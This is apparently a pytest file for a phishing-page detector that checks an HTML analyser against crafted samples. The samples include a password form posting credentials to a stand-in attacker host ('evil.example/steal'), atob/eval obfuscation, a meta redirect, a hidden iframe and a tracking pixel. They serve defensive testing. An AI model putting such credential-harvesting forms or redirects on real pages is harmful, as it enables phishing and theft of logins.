"""Tests for static HTML inspection."""

from __future__ import annotations

from phishtrace.html_scan import analyse_html


def test_password_form_detected():
    html = (
        '<form action="https://evil.example/steal">'
        '<input type="text" name="user">'
        '<input type="password" name="pass"></form>'
    )
    result = analyse_html(html)
    assert result["forms"] == 1
    assert result["password_form"] is True
    assert result["form_actions"] == ["https://evil.example/steal"]


def test_obfuscated_javascript():
    html = "<html><script>var x = atob('QUJD'); eval(x); document.write('x');</script></html>"
    result = analyse_html(html)
    assert result["scripts"] == 1
    assert "atob(" in result["obfuscation"]
    assert "eval(" in result["obfuscation"]


def test_long_base64_script():
    blob = "A" * 250
    result = analyse_html(f"<script>var p='{blob}';</script>")
    assert "long base64 string" in result["obfuscation"]


def test_meta_refresh_hidden_text_pixel_and_iframe():
    html = (
        '<meta http-equiv="refresh" content="0; url=https://evil.example/">'
        '<div style="display:none">hidden</div>'
        '<img src="https://track.example/p.gif" width="1" height="1">'
        '<iframe src="https://evil.example/frame"></iframe>'
        '<div style="color:#ffffff">white on white</div>'
    )
    result = analyse_html(html)
    assert result["meta_refresh"] == ["https://evil.example/"]
    assert result["hidden_text"] is True
    assert result["tracking_pixels"] == 1
    assert result["iframes"] == ["https://evil.example/frame"]


def test_data_uri_detected():
    result = analyse_html('<img src="data:image/gif;base64,AAAA">')
    assert result["data_uri"] is True


def test_empty_html():
    result = analyse_html("")
    assert result["forms"] == 0
    assert result["password_form"] is False
